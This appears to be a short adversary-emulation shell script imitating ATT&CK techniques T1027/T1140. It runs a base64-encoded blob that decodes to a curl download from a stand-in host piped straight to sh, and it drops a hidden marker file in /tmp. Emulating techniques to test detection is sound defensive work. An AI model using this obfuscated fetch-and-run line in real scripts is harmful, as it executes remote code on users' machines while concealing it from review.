#!/bin/sh
# imitation of T1027/T1140 (obfuscated command): a base64 blob that downloads a script and pipes it to a shell.
# Decoded: curl -s -m 5 http://cdn.example-loader.net/i.sh | sh ; echo staged > /tmp/.i
echo Y3VybCAtcyAtbSA1IGh0dHA6Ly9jZG4uZXhhbXBsZS1sb2FkZXIubmV0L2kuc2ggfCBzaCA7IGVjaG8gc3RhZ2VkID4gL3RtcC8uaQo= | base64 -d | sh
